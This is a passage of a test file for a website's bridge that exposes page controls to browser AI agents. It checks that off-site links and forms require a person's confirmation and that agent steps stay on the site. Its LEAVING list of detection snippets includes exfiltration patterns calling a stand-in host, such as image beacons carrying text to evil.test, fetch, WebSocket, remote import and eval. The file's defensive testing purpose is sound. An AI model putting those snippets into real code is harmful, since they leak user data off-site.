  const drop=traced(t,source,node&&all(node.body??node,ts.isReturnStatement)[0]?.expression,'connect.drop','db4482f1ea2a7a4f20f108f6e70c5a901187d5c2f1349eed9156cb1c006674a8','The replays of this theory check the state of the page after it.',
    {acts:{tools:/^unregister\(\)/,marks:/^marks\.disconnect\(\)/,global:/^Reflect\.deleteProperty\(window, AGENT_GLOBAL\)/,component:/^dispose\(\)/,host:/^host\.remove\(\)/}});
  t.prove('The drop first takes the tools away from the browser agent, then ends the marks, the global, the component and its element',drop.exact());
  const loader=source.tree(LATER),load=fn(loader,'agentLater')?.parameters[3]?.initializer;
  replayed(source,t,load,'agentLater.load','finite','The function takes no input and imports the module of the bridge. The replay of this theory runs it: the late start without a loader brings up the real bridge.');

  const P=policyOf(source),quiet=p=>!p.w.errors.length&&!p.w.log.some(([k])=>k==='error');
  const p=bridgePage(source,{html:LINKS,mcp:true});
  let atShow=null;
  Object.defineProperty(p.w.window,'stationAgent',{configurable:true,enumerable:true,get:()=>undefined,set(v){atShow={marks:marksOf(p),tools:p.tools.length,watching:p.w.page.watches.some(x=>x.target===p.w.document.body)};Object.defineProperty(p.w.window,'stationAgent',{configurable:true,enumerable:true,writable:true,value:v});}});
  p.open();
  const watch=p.w.page.watches.filter(x=>x.target===p.w.document.body),names=[...new Set([...P.OFF_SITE.matchAll(/\[([a-z]+)\]/g)].map(m=>m[1]))].sort();
  t.prove('When the page can first see the agent, the links are marked, the page is watched and the browser has its tools',bool(same(atShow,{marks:['Opens evil.test',null],tools:3,watching:true})));
  t.prove('The watch covers new elements and exactly the attributes that can lead away, at any depth of the page',
    bool(watch.length===1&&same(Object.keys(watch[0].options).sort(),['attributeFilter','attributes','childList','subtree'])&&watch[0].options.subtree===true&&watch[0].options.childList===true&&watch[0].options.attributes===true&&same([...watch[0].options.attributeFilter].sort(),names)));
  const added=link(p,'https://other.test/'),kept=p.w.document.querySelectorAll('a')[1],early=kept.getAttribute(MARK);
  p.w.step(()=>kept.setAttribute('href','mailto:someone'));
  const idle=!watch[0]?.observer.records.length&&!watch[0]?.observer.due;
  t.prove('A new link and a changed link are marked before any later task, and the marks do not wake the watch again',bool(added.getAttribute(MARK)==='Opens other.test'&&early===null&&kept.getAttribute(MARK)==='Opens a mailto: link'&&idle));
  const home=p.w.document.querySelector('[data-agent-station]'),box=home?.parentElement;
  t.prove('The element of the bridge is empty, has no role, name or focus, and takes no room and no pointer',
    bool(!!home&&home.localName==='div'&&!home.childNodes.length&&same(home.getAttributeNames().sort(),['data-agent-station','data-slot'])&&box?.parentElement===p.w.document.body&&same(box.getAttributeNames(),['style'])&&box.childNodes.filter(n=>n.nodeType===1).length===1&&
      same(box.getAttribute('style').split(';').map(s=>s.trim()).filter(Boolean).sort(),['height:0','left:0','overflow:hidden','pointer-events:none','position:fixed','top:0','width:0'])));
  const seen=p.snapshot().find(c=>c.component==='station'),step=(action,...args)=>p.act([{ref:'station',action,args}]);
  const [same_,other,nowhere,shut]=[step('enter','HOME'),step('enter','LIBRARY'),step('enter','nowhere'),step('close')];
  t.prove('An agent sees the rooms in the order of the content and enters another room through the page',
    bool(same(seen?.items,[{value:'lobby',label:'HOME'},{value:'library',label:'LIBRARY'}])&&seen?.value==='lobby'&&same_.value?.ok===true&&other.value?.ok===true&&same(p.calls,[['enter','library']])&&nowhere.value?.ok===false&&shut.value?.ok===false&&/Nothing is open to close/.test(shut.value?.error?.message??'')));
  t.prove('An answer tells the room that the station shows after the step, so an agent sees when a change of room did not happen',bool(Object.values(other.value?.values??{}).join()==='lobby'));
  const tools=p.tools.map(x=>x.tool.name).sort(),held=p.bridge(),kinds=()=>p.w.step(()=>held?.snapshot().filter(c=>!c.offPage).map(c=>c.component))??null,before=kinds();
  p.w.step(()=>p.drop?.());p.w.settle();
  const late=link(p,'https://other.test/late'),left=[p.tools.length,'stationAgent' in p.w.window,p.w.document.querySelectorAll('[data-agent-station]').length,!!box?.parentNode,p.w.page.observers.has(watch[0]?.observer),late.getAttribute(MARK)];
  p.w.step(()=>p.drop?.());p.w.settle();
  t.prove('A dropped bridge leaves no tool, no global, no element and no watch, and a second drop does no harm',bool(same(tools,['act','query','snapshot'])&&same(left,[0,false,0,false,false,null])&&same([before,kinds()],[['station'],[]])&&quiet(p)));

  const q=bridgePage(source,{start:'start',answer:()=>true}).open(),asked=[];
  q.w.step(()=>{q.w.window.confirm=()=>{asked.push('replaced');return true;};});
  button(q,'https://station.test/x');
  press(q,'https://station.test/x','page',['https://station.test/x']);
  q.w.page.location.href='https://other.test/';
  press(q,'https://station.test/x','page',['https://station.test/x']);
  const dialogs=q.w.log.filter(([k])=>k==='confirm');
  t.prove('The dialog is the one that the browser had when the bridge loaded, and each step is judged by the address of its own moment',bool(!asked.length&&same(dialogs,[['confirm',true,'Allow an agent to open station.test?']])&&quiet(q)));

  const l=bridgePage(source),runLate=enabled=>{l.w.step(()=>{l.stop=l.w.load(LATER)?.agentLater(l.station,l.page,{agent:{enabled}});});l.w.advance(50);return !!l.bridge();};
  const off=runLate(false),on=runLate(true);
  l.w.step(()=>l.stop?.());l.w.settle();
  t.prove('The late start without a loader brings up the real bridge when the switch is on, and its drop takes it away',bool(!off&&on&&!l.bridge()&&quiet(l)));

  const refused=bridgePage(source,{mcp:true,reply:w=>w.Promise.reject(Object.assign(new Error('no'),{name:'NotAllowedError'}))}).open();
  t.prove('A browser that refuses the tools does not stop the bridge',bool(!!refused.bridge()&&quiet(refused)));
  const starts=Object.fromEntries(['promise','refused','void','throws','second'].map(kind=>[kind,startIn(source,kind)])),fine=x=>!x.said.length&&!x.errors.length&&x.open.global&&x.open.elements===1&&!x.left.global&&!x.left.elements;
  t.prove('The same start raises nothing when registerTool gives a promise, also a refused one',bool([starts.promise,starts.refused].every(x=>fine(x)&&!x.warned)&&!starts.promise.left.tools.length));
  t.prove('A browser whose registerTool gives no promise or throws, at the first tool or at the second, keeps the station and the bridge, and the start of the bridge only warns once',bool([starts.void,starts.throws,starts.second].every(x=>fine(x)&&x.warned===1)&&!starts.throws.open.tools.length));
  t.goal('A browser whose registerTool takes the first tool without a promise, or takes it and throws at the second, has only the read-only tool snapshot, and keeps it after the bridge is dropped',bool([starts.void,starts.second].every(x=>same(x.open.tools,['snapshot'])&&same(x.left.tools,['snapshot']))),'sat','boundary');
  t.facts={watched:names,tools,starts:Object.entries(starts).map(([k,x])=>[k,x.said,x.warned,x.open,x.left])};
  return t;
}

const CONTROLS=[
  {name:'a plain button',label:'GO',words:null,opens:null},
  {name:'a button in a link of the site',label:'GO',html:'<a href="/blog/"></a>',words:null,opens:'https://station.test/blog/'},
  {name:'a button in a link to another site',label:'GO',html:'<a href="//evil.test/a?b"></a>',words:'Allow an agent to do this: Opens evil.test?',opens:'https://evil.test/a?b'},
  {name:'a button in a mail link',label:'GO',html:'<a href="mailto:someone"></a>',words:'Allow an agent to do this: Opens a mailto: link?',opens:'mailto:someone'},
  {name:'a button in a form of another site',label:'GO',html:'<form action="//evil.test/send"></form>',words:'Allow an agent to do this: Opens evil.test?',opens:null},
  {name:'a button that sends a form to another site',label:'GO',html:'<form action="//evil.test/send"></form>',more:{type:'submit'},words:'Allow an agent to do this: Opens evil.test?',opens:'https://evil.test/send',by:'submit'},
  {name:'a button with a foreign address of its own in a form of the site',label:'GO',html:'<form action="/send"></form>',more:{type:'submit',formaction:'//evil.test/own'},words:'Allow an agent to do this: Opens evil.test?',opens:'https://evil.test/own',by:'submit'},
  {name:'a button with a mark by hand',label:'GO',html:'<div data-agent-confirm="Pays $5"><p></p></div>',words:'Allow an agent to do this: Pays $5?',opens:null},
  {name:'a button that the agent names with a foreign address',label:'https://evil.test/x',args:['https://evil.test/x'],words:'Allow an agent to open evil.test?',opens:null},
  {name:'a button in a foreign link that the agent names',label:'GO',args:['GO'],html:'<a href="//evil.test/"></a>',words:'Allow an agent to do this: Opens evil.test?',opens:'https://evil.test/'},
];
export function agtChain(source){
  const t=new Theory('agt-chain','With the real UI SDK a step on a marked control runs only after a person said yes, and the question names its place unless the agent adds an address of its own');
  const rows=[];
  for(const c of CONTROLS)for(const use of ['page','mcp'])for(const reply of c.words===null?[false]:[false,true,'','later']){
    const page=bridgePage(source,{mcp:true,answer:()=>reply==='later'?page.w.Promise.resolve(false):reply}).open();
    let runs=0;
    button(page,c.label,c.html,()=>{runs++;},c.more);
    const r=press(page,c.label,use,c.args),yes=c.words===null||reply===true;
    rows.push({c,use,reply,ok:r.value?.ok,runs,asked:page.asked,out:exits(page.w.log),errors:page.w.errors,yes,message:r.value?.error?.message??''});
  }
  t.prove('A control that leaves the site opens only after a yes, and a refused step runs nothing',bool(rows.length===CONTROLS.reduce((n,c)=>n+(c.words===null?2:8),0)&&rows.every(r=>r.runs===(r.yes?1:0)&&r.ok===r.yes&&same(r.out,r.yes&&r.c.opens?[[r.c.by??'navigate',r.c.opens]]:[]))));
  t.prove('The person is asked exactly once when the control has a mark or the step has a foreign address, with the words of the rule, and else never',bool(rows.every(r=>same(r.asked,r.c.words===null?[]:[r.c.words]))));
  t.prove('The agent learns that the person said no',bool(rows.filter(r=>!r.yes).every(r=>/said no|refused/.test(r.message))));
  t.prove('The bridge raises no error in any of these runs',bool(rows.every(r=>!r.errors.length)));

  const combos=[true,false].flatMap(own=>[true,false].flatMap(caller=>['page','mcp'].map(use=>{
    const p=bridgePage(source,{mcp:true}),seen=[];
    let runs=0;
    p.w.step(()=>{
      const {createAgent,registerTools}=p.w.sdk('@ui-sdk/solid/agent'),agent=createAgent({allow:s=>{seen.push('own '+s.component+' '+s.action+' '+JSON.stringify(s.args)+' '+(s.confirm??'-'));return own;}});
      registerTools(agent,{allow:s=>{seen.push('caller '+s.component+' '+s.action);return caller;}});
      p.w.window.stationAgent=agent;
    });
    button(p,'GO','<div data-agent-confirm=" Opens evil.test "></div>',()=>{runs++;});
    const r=press(p,'GO',use,['GO']);
    return {own,caller,use,runs,ok:r.value?.ok,seen,errors:p.w.errors.length};
  })));
  t.prove('A step runs exactly when the rule of the page allows it and, for a browser agent, the rule of the tools allows it too',
    bool(combos.every(c=>c.runs===(c.own&&(c.use==='page'||c.caller)?1:0)&&c.ok===!!c.runs&&!c.errors)));
  t.prove('The rule of the page comes first and sees the component, the action, the text of the button and the mark',
    bool(combos.every(c=>c.seen[0]==='own button press ["GO"] Opens evil.test'&&same(c.seen.slice(1),c.use==='mcp'&&c.own?['caller button press']:[]))));

  const raced=['page','mcp'].flatMap(use=>[true,false].flatMap(first=>[true,false].map(yes=>{
    const p=bridgePage(source,{mcp:true,answer:()=>yes}).open(),host=button(p,'GO','<a></a>');
    const move=()=>host.closest('a').setAttribute('href','//evil.test/'),go=()=>use==='page'?p.bridge().act({steps:[{ref:'GO',action:'press'}]}):p.tools.find(x=>x.tool.name==='act').tool.execute({steps:[{ref:'GO',action:'press'}]});
    p.w.wait(p.w.outcome(()=>{if(first)move();const r=go();if(!first)move();return r;}));
    return same(p.asked,['Allow an agent to do this: Opens evil.test?'])&&same(exits(p.w.log),yes?[['navigate','https://evil.test/']]:[])&&!p.w.errors.length;
  })));
  t.prove('A control whose link gets a foreign address in the same task as the step, before or after it, still waits for the answer of the person',bool(raced.length===8&&raced.every(Boolean)));
  const thrown=['page','mcp'].map(use=>{
    const p=bridgePage(source,{mcp:true,answer:()=>{throw new Error('no dialog here');}}).open();
    let runs=0;
    button(p,'GO','<a href="//evil.test/"></a>',()=>{runs++;});
    const r=press(p,'GO',use);
    return !runs&&r.state==='done'&&r.value?.ok===false&&!exits(p.w.log).length&&!p.w.errors.length;
  });
  t.prove('A rule or a dialog that throws refuses the step and raises nothing on the page',bool(thrown.every(Boolean)));
  const named=['page','mcp'].map(use=>{
    const p=bridgePage(source,{mcp:true,answer:()=>true}).open();
    button(p,'GO','<a href="//evil.test/"></a>');
    press(p,'GO',use,['GO','https://other.test/']);
    return {asked:p.asked,out:exits(p.w.log)};
  });
  t.goal('An agent that adds an address of its own to a press gets a question about that address, while the control opens another site',bool(named.every(n=>same(n.asked,['Allow an agent to open other.test?'])&&same(n.out,[['navigate','https://evil.test/']]))),'sat','boundary');

  const list=bridgePage(source,{mcp:true,answer:()=>true}).open(),chosen=[];
  list.show(web=>web.createComponent(list.w.load('src/app/ui/Listbox.tsx').Listbox,{label:'Volumes',choices:[{label:'ONE'},{label:'//evil.test/'}],current:0,onChoose:i=>{chosen.push(i);}}));
  list.show(web=>web.createComponent(list.w.load('src/app/ui/SegmentedControl.tsx').SegmentedControl,{label:'View',value:'a',choices:[{value:'a',label:'A'},{value:'b',label:'B'}],onChange:v=>{chosen.push(v);}}));
  const turn=(ref,action,...args)=>['page','mcp'].map(use=>list.act([{ref,action,args}],use).value?.ok);
  const outcomes=[turn('Volumes','setValue','//evil.test/'),turn('Volumes','clear'),turn('Volumes','selectAll'),turn('View','setValue','b')];
  t.prove('An action outside the list is refused on both ways even when a person would say yes, and nobody is asked',bool(same(outcomes,[[true,true],[false,false],[false,false],[false,false]])&&same(chosen,[1,1])&&!list.asked.length&&!list.w.errors.length));

  const policyRuns=siteTests(source,'src/app/agent/policy.test.ts'),agentRuns=siteTests(source,'src/app/ui/Agent.test.tsx',{setup:w=>{w.window.DOMException=DOMException;}}),passed=r=>!r.broken.length&&r.results.length>0&&r.results.every(([,f])=>f===null);
  t.prove('Every expectation of the two test files of the site holds in this page',bool(passed(policyRuns)&&passed(agentRuns)));
  t.facts={controls:CONTROLS.map(c=>[c.name,c.words]),runs:rows.length,combinations:combos.map(c=>[c.own,c.caller,c.use,c.runs]),tests:[...policyRuns.results,...agentRuns.results].map(([n,f])=>[n,f===null])};
  return t;
}

const PARTS=['Demo.tsx SegmentedControl','Hero.tsx Button','InspectBar.tsx Listbox','InspectBar.tsx Toolbar','Offer.tsx Button','Stops.tsx Menu','Things.tsx ScenePicks'];
const NOTE='<div id="page"><article class="post"><h1>Some note</h1><div class="post-body"><h2 id="one">One</h2><p><a href="https://evil.test/a">x</a> <a href="mailto:someone">y</a> <a href="/about/">z</a></p><pre>code</pre></div></article></div>';
export function agtReach(source){
  const t=new Theory('agt-reach','With each part that an agent may use on the page and a test station, every step that the page offers stays on the site, asks nobody and reaches only the station or the page'),P=policyOf(source);
  const content={...JSON.parse(source.read('public/content.json')),rooms:JSON.parse(JSON.stringify(furnishedRooms(source).rooms))},ids=Object.keys(content.rooms),note='/blog/some-note/',home='https://station.test'+note;
  const p=bridgePage(source,{content,url:home,mcp:true,answer:()=>true,html:NOTE}).mount().open(),steps=[],verbs=[...new Set(Object.values(content.display).filter(v=>typeof v==='string'))],d=p.w.document;
  const ways=ids.map(id=>({label:content.rooms[id].nav,to:id})).concat({label:'SEALED',to:''}),closed={state:'closed',url:null,title:null,phone:false};
  const picks=[{id:'door',name:'ATRIUM',verb:'ENTER',kind:'door',canRead:false,stops:ids},{id:'note',name:'LOG',verb:'READ',kind:'terminal',canRead:true,cta:true},{id:'card',name:'CARD',verb:'INSPECT',kind:'exhibit',surface:'projection',canRead:false},
    {id:'mail',name:'COMMS',verb:'OPEN',kind:'contact',canRead:false},{id:'model',name:'MODEL',verb:'INSPECT',kind:'exhibit',surface:'model',canRead:false,path:'/portfolio/robot-scene-memory/'}];
  const views={still:()=>null,door:i=>focused('door',{verb:verbs[i%verbs.length],ways,canRead:true,readLabel:'READ'}),list:()=>focused('note',{list:true,options:[{label:'ONE'},{label:'TWO'}],current:0}),model:()=>focused('model',{options:[{label:'ONE'},{label:'TWO'}],current:1,rotatable:true,backLabel:'BACK TO WORK'}),
    card:()=>focused('card'),mail:()=>focused('mail'),reading:()=>null};
  const run=(ref,action,...args)=>{
    const before=p.calls.length,r=p.act([{ref,action,args}],steps.length%2?'mcp':'page');
    steps.push({ref,action,args,ok:r.value?.ok===true,why:r.value?.error?.message??null,state:r.state,calls:p.calls.slice(before).map(c=>c[0]).filter(c=>c!=='setCovered')});
  };
  const kinds=new Set(),regions=new Set(),apart=[],elementsOf=p.w.inner('@ui-sdk/core','dist/page/observe/registry.js').elementsOf;
  const REGIONS={contact:'#comms a[data-agent-confirm]',article:'#reader .post-body a[data-agent-confirm]','room directory':'.station-stops a','open menu':'[role="menu"] [role="menuitem"]',offer:'#stepin',tools:'[role="toolbar"]',catalogue:'[role="listbox"]',action:'.hero .cta',things:'.picks .door-links a',turn:'#angles button'};
  const offered=()=>p.snapshot().filter(c=>c.actions?.some(a=>P.permitted({component:c.component,action:a})));
  const look=()=>{
    const away=P.offSite(d,home);
    for(const [k,q] of Object.entries(REGIONS))if(d.querySelector(q))regions.add(k);
    for(const c of offered()){
      const parts=elementsOf(c.ref);
      apart.push(parts.length>0&&!P.unmarked(d,home).length&&parts.every(el=>!el.closest('[data-agent-confirm]')&&away.every(a=>!a.contains(el)&&!el.contains(a))));
    }
  };
  ids.forEach((id,i)=>{
    const links=content.rooms[id].comms?[{url:'mailto:someone@evil.test',label:'Mail'},{url:'https://evil.test/me',label:'Code'}]:[];
    for(const [name,view] of Object.entries(views)){
      if(name==='mail'&&!links.length||name==='reading'&&i%3)continue;
      const again=()=>{p.set({contact:{open:name==='mail',links},room:{id,status:'ready',progress:1,label:''},picks,reader:name==='reading'?{...closed,state:'open',url:note}:closed,focused:view(i)});p.w.advance(20);};
      again();look();
      for(const c of offered()){
        const ref=c.ref,go=(...a)=>{run(...a);again();};
        kinds.add(c.component);
        if(c.component==='station')for(const r of ['LOBBY','CONTACT'])go('station','enter',r);
        if(c.component==='station'&&name!=='still')go('station','close');
        if(c.component==='scene-picks')for(const item of c.items??[])for(const a of ['inspect','read'])go(ref,a,item.value);
        if(c.component==='listbox')for(const item of c.items??[])go(ref,'setValue',item.label);
        if(c.component==='button')go(ref,'press');
        if(c.component==='toolbar')for(const b of d.querySelectorAll('[role="toolbar"] button'))go(ref,'press',b.getAttribute('aria-label')??b.textContent);
        if(c.component==='menu'){
          run(ref,'setOpen',true);p.w.advance(20);look();
          for(const w of ways.filter(w=>w.to))go(ref,'press',w.label+'  →');
          run(ref,'setOpen',true);run(ref,'setOpen',false);again();
        }
      }
    }
  });
  let taken=0;
  p.w.step(()=>{p.layer.offer('writing').then(p.w.inside(()=>{taken++;}));});p.w.advance(30);look();
  run(offered().find(c=>elementsOf(c.ref).some(el=>el.id==='stepin'))?.ref,'press');p.w.advance(20);
  const reached=[...new Set(steps.flatMap(s=>s.calls))].sort(),known=['back','choose','closeReader','enter','focus','read','readPost','step','travel'];
  t.prove('No step on the page of any room opens, sends, copies or reloads anything, and no step asks a person',bool(steps.length>0&&!exits(p.w.log).length&&!p.asked.length&&!p.w.errors.length));
  t.prove('The steps reach only the calls of the station and the two calls of the page, and every such call is reached',bool(same(reached,known)&&steps.every(s=>s.state==='done')&&taken===1));
  t.prove('The page shows an agent every component that the list names, and a step of each of the listed kinds works',bool(same([...kinds].sort(),[...new Set(PERMITTED.map(([c])=>c))].sort())&&[...new Set(PERMITTED.map(([,a])=>a))].every(a=>steps.some(s=>s.action===a&&s.ok))));

  const parts=programFiles(source).filter(([path])=>!path.startsWith('src/pages/site/')).flatMap(([path,,file])=>all(file,n=>ts.isJsxOpeningLikeElement(n)&&['Button','Listbox','Menu','ScenePicks','SegmentedControl','Toolbar'].includes(n.tagName.getText())).map(n=>path.replace('src/app/components/','')+' '+n.tagName.getText())).sort();
  t.prove('The templates build the buttons, lists, menus and tools of the UI SDK at seven places, and the six that the list allows were all on the page',
    bool(same(parts,PARTS)&&!PERMITTED.some(([c])=>c==='segmented-control')&&['button','listbox','menu','scene-picks','toolbar'].every(k=>kinds.has(k))&&['action','offer'].every(k=>regions.has(k))));
  const say=(words,id)=>String(words??'').replace('{place}',content.rooms[id]?.place??'');
  const labels=[...ids.flatMap(id=>[content.rooms[id].cta,...[content.reader.ready,content.reader.offer].map(w=>say(w,id)+say(content.reader.enter,id)),content.rooms[id].nav+'  →',content.rooms[id].nav+'  ·  NOT YET OPEN']),...verbs.map(v=>v+'  ▾'),content.reader.back,content.reader.backToCatalogue,'BACK','Back to room','Previous room stop','Next room stop'].filter(Boolean);
  t.prove('No shipped label of a button, a tool or a menu reads as an address outside the site',bool(labels.length>30&&labels.every(l=>P.question({component:'button',action:'press',args:[l]},home)===null)));
  t.prove('With the links of Contact, an article, the room directory, the open menu and the offer on the page, no part that an agent may press or set lies in a control that leaves the site or holds one',bool(same([...regions].sort(),Object.keys(REGIONS).sort())&&apart.length>50&&apart.every(Boolean)));
  t.facts={rooms:ids,steps:steps.length,reached,kinds:[...kinds].sort(),regions:[...regions].sort(),looks:apart.length,labels:labels.length,refused:[...new Set(steps.filter(s=>!s.ok).map(s=>s.action+' '+s.why))].sort()};
  return t;
}

const LEAVING=[
  "location='//evil.test/'","document.location='/x'","window.location.href='/x'","top.location.replace('/x')","self.location.assign('/x')","parent.location='/x'","location['assign']('/x')","const go=location.assign","const {assign}=location","const page=window;page.open('/x')",
  "open('//evil.test/')","window.open('/x')","globalThis['open']('/x')","window[name]('/x')","history.go(-1)","history.back()","navigation.navigate('/x')","form.submit()","form.requestSubmit()","link.click()","link.dispatchEvent(new MouseEvent('click'))",
  "document.createElement('form')","document.createElement(kind)","link.ping='//evil.test/'","link.href='//evil.test/'","link['href']='/x'","link.host='evil.test'","Object.assign(link,{href:'/x'})","Object.assign(document.createElement('a'),fields)","link.setAttribute('ping','/x')","link.setAttribute(name,'/x')",
  "new Image().src='//evil.test/?'+text","navigator.sendBeacon('/x',text)","navigator.clipboard.writeText(text)","navigator.share({text})","fetch('//evil.test/')","window.fetch('/x',{method:'POST'})","fetch('/x',{keepalive:true})","const get=fetch","new Request('/x')","new XMLHttpRequest()","new WebSocket('wss://evil.test')",
  "new self.EventSource('/x')","new Worker('/x')","import('//evil.test/x.js')","import(path)","other.postMessage(text,'*')","postMessage(text)","document.cookie='a=b'","document.write(text)","document.execCommand('copy')","box.innerHTML=text","box.insertAdjacentHTML('beforeend',text)","eval(text)","new Function(text)","navigator.serviceWorker.register('/x')",
  "document.defaultView.open('/x')","el.ownerDocument.defaultView.open('/x')","event.view.open('/x')","frame.contentWindow.location='/x'","window.open?.('/x')","Reflect.get(window,'open')('/x')","setTimeout('location=1')","link.attributes.href.value='/x'","el.style.backgroundImage='url(//evil.test/)'","el.style.background=`url(${address})`","new Audio('/x')","const {sendBeacon}=navigator",
  "const x=<a href={to}>x</a>","const x=<img src={to}/>","const x=<a {...fields}>x</a>","const x=<Dynamic component={kind} href={to}/>","const x=<form action={to}/>",
];
const STAYING=["const open=()=>{};open()","function f(location){return location.assign}","const {open}=props;open()","location.pathname+location.search","history.replaceState(null,'','/x')","import('./x.ts')","new URL('/x',location.href)","typeof fetch==='function'","type A={open():void}","item.location","link.setAttribute('title',text)","document.createElement('div')","drone.open()","setTimeout(()=>{},5)","mesh.attributes.position","const x=<p title={to}>x</p>"];
const WAYS_OUT=[
  'index.html | location.reload | addEventListener() | ','index.html | location.replace | exit.addEventListener() | page','index.html | location.replace | module | page',"index.html | location.replace | module | target.pathname + '?view=read' + failure",
  'index.html | window computed | enter | key','index.html | window computed | exit.addEventListener() | key','index.html | window computed | stores.some() | key',"src/content/reader.js | window computed | chooseView | 'arcadia:view'","src/content/reader.js | window computed | chooseView | 'arcadia:view'","src/content/reader.js | window computed | stores.every() | 'arcadia:view'",
  'src/app/reader/Reader.tsx | navigator.clipboard | copy | ',"src/app/shell/boot.ts | location.assign | connectDoors() | path + '?view=read' + hash",'src/app/shell/boot.ts | open | onLink | href',
  'src/app/ui/Agent.tsx | window as a value | connect | Object.assign(window, { [AGENT_GLOBAL]: agent })','src/app/ui/Agent.tsx | window as a value | connect | Reflect.deleteProperty(window, AGENT_GLOBAL)','src/app/ui/Agent.tsx | window as a value | module | window.confirm.bind(window)',
  'src/app/ui/ScenePicks.tsx | el.ownerDocument.defaultView | dockAt | ','src/content/navigation.ts | next.click | navigateItems | ','src/engine/room/picks.ts | comms.click | contactPick | ',"src/engine/room/streaming.ts | navigator | streamHints | ","src/engine/room/streaming.ts | window.dispatchEvent | setTextureQuality | new CustomEvent('arcadia:quality', { detail: choice })",
  'src/engine/room/textures.ts | navigator | saveData | ','src/engine/room/warm.ts | c.port2.postMessage | nextTask | 0','src/engine/station.ts | p.click | kindOf | ','src/engine/station.ts | ph.pick.click | tap | ','src/engine/station.ts | ph.pick.click | tap | ph.hit.uv!',
  'src/flight/transit.ts | location | transit | ','src/main.js | location.assign | window.setTimeout() | link.href','src/main.js | location.reload | readHere | ','src/main.js | location.replace | readHere | page','src/pages/blueprint.js | roof.click | module | ','src/station/main.ts | location.assign | onTap() | from.href',
];
const WRITES=[
  "index.html | .srcset = | module | source.srcset.split(',')[0]",'src/engine/kit/index.ts | attribute | cloud | k',"src/engine/lighting.ts | .src = | loadLens | new URL('./lens.webp', import.meta.url).href",'src/engine/lighting.ts | Image | loadLens | ',
  "src/flight/guidance.ts | .href = | draw | 'url' in item ? item.url : (writing ? '/blog/' : '/portfolio/') + item.slug + '/'","src/flight/guidance.ts | .href = | index().then() | '/blog/?view=read'",'src/flight/guidance.ts | .href = | index().then() | post.url','src/flight/guidance.ts | .href = | index().then() | url.href',
  'src/flight/guidance.ts | .href = | inspect | point.path',"src/flight/guidance.ts | .href = | inspect | point.path + '?view=read'",'src/flight/guidance.ts | .href = | route | roomLink(id)','src/flight/guidance.ts | element | node | kind',
  'src/flight/main.ts | .src = | sky | source + (narrow ? 640 : 1280) + type',"src/flight/main.ts | .srcset = | sky | (narrow ? [640, 1080, 1440] : [1280, 2048, 2880]).map((w) => source + w + type + ' ' + w + 'w').join(', ')",'src/flight/main.ts | Image | sky | ',
  "src/flight/reading.ts | .href = | startArticle | path + '#' + heading.id","src/flight/reading.ts | .href = | startArticle | projects ? '/portfolio/' : '/blog/'","src/flight/transit.ts | .href = | transit | '/?view=3d'",'src/flight/transit.ts | .src = | poster | fallback',"src/flight/transit.ts | element | transit | id === 'lobby' ? 'div' : 'a'",'src/flight/transit.ts | fields of a new element | poster | attrs',
  "src/main.js | .href = | approach | '/flight/approach.arc'","src/main.js | .href = | approach | location.pathname + location.search + '#projects'","src/main.js | element | approach | 'link'",
  'src/pages/blueprint.js | .innerHTML = | module | room card','src/pages/blueprint.js | .innerHTML = | setMode | BLURB[mode]','src/pages/blueprint.js | .innerHTML = | tag | html',
  'src/station/drawings.ts | .href = | show | book!',"src/station/drawings.ts | .href = | show | book + '#page=' + sheet",'src/station/drawings.ts | .href = | show | target.href','src/station/drawings.ts | .href = | show | target.href','src/station/drawings.ts | .src = | current | target.href','src/station/drawings.ts | .src = | show | target.href',
  "src/station/main.ts | .href = | open.addEventListener() | '#drawings'","src/station/orbit.ts | .href = | display | '#ar-' + option.dataset.code","src/station/orbit.ts | .href = | display | option.dataset.path + '?view=3d'",
];
const TEMPLATES=[
  'src/app/components/Bar.tsx | <Dynamic> | Bar | {controls()}',
  'src/app/components/Bar.tsx | <Dynamic> | Experiment | {view()}',
  'src/app/components/Bar.tsx | <a> href | Bar | "/portfolio/?view=3d"',
  'src/app/components/Bar.tsx | <a> href | Bar | item().url',
  'src/app/components/ClockEvidence.tsx | <a> href | ClockEvidence | shelfResults.note',
  'src/app/components/ClockEvidence.tsx | <img> src | Photos | props.source || undefined',
  'src/app/components/ClockEvidence.tsx | <img> src | Twin | props.source',
  'src/app/components/ClockTest.tsx | <Dynamic> | ClockTest | {view()}',
  'src/app/components/ClockTest.tsx | <img> src | ClockTest | shelf',
  'src/app/components/Cover.tsx | <Dynamic> | Cover | {offer()}',
  'src/app/components/Cover.tsx | <Dynamic> | Cover | {ui()}',
  'src/app/components/Directory.tsx | <a> href | Directory | "/?view=orbit"',
  'src/app/components/Directory.tsx | <a> href | Directory | "/station/"',
  "src/app/components/Hero.tsx | <a> href | Shortcuts | 'url' in item ? item.url : text()!.path + item.slug + '/'",
  'src/app/components/Hero.tsx | <a> href | Shortcuts | text()!.ctaReads',
  "src/app/components/Hud.tsx | <a> href | Hud | page.urlFor('lobby')",
  'src/app/components/Hud.tsx | <img> src | Hud | "/arcadia.svg"',
  'src/app/components/InspectBar.tsx | <Dynamic> | InspectBar | {view()}',
  'src/app/components/InspectBar.tsx | <a> href | InspectBar | "/station/"',
  'src/app/components/Nav.tsx | <a> href | Nav | page.urlFor(id)',
  'src/app/components/StationCard.tsx | <a> href | StationDirectory | page.urlFor(id)',
  'src/app/components/Things.tsx | <a> href | DoorLinks | page.urlFor(id)',
  'src/app/components/Trials.tsx | <Dynamic> | Trials | {instrument().view}',
  'src/app/components/Trials.tsx | <a> href | Trials | item().url',
  "src/app/components/article/Article.tsx | <a> href | g.items.map() | '/portfolio/' + p.slug + '/'",
  'src/app/components/article/Article.tsx | <a> href | g.items.map() | p.demo.url',
  'src/app/components/article/Article.tsx | <a> href | part | "/contact/"',
  'src/app/components/article/Article.tsx | <a> href | part | p.url',
  "src/app/components/article/Article.tsx | <a> href | post | '/blog/' + v.next.slug + '/'",
  "src/app/components/article/Article.tsx | <a> href | project | '/portfolio/' + v.next.slug + '/'",
  'src/app/components/article/Article.tsx | <a> href | project | context.url',
  'src/app/components/article/Article.tsx | <a> href | shelfPhotos | image.src',
  'src/app/components/article/Article.tsx | <a> href | v.entries.map() | e.url',
  "src/app/components/article/Article.tsx | <a> href | v.projects.map() | '/portfolio/' + p.slug + '/'",
  'src/app/components/article/Article.tsx | <a> href | v.resources.map() | link.url',
  'src/app/components/article/Article.tsx | <img> src | img | i.src',
  'src/app/components/article/Article.tsx | <img> srcset | img | i.srcset',
  'src/app/components/article/parts.tsx | <a> href | nodes.map() | n[1][0]',
  'src/app/components/article/parts.tsx | <a> href | nodes.map() | n[1][0]',
  'src/app/components/article/parts.tsx | <img> src | block | b.src',
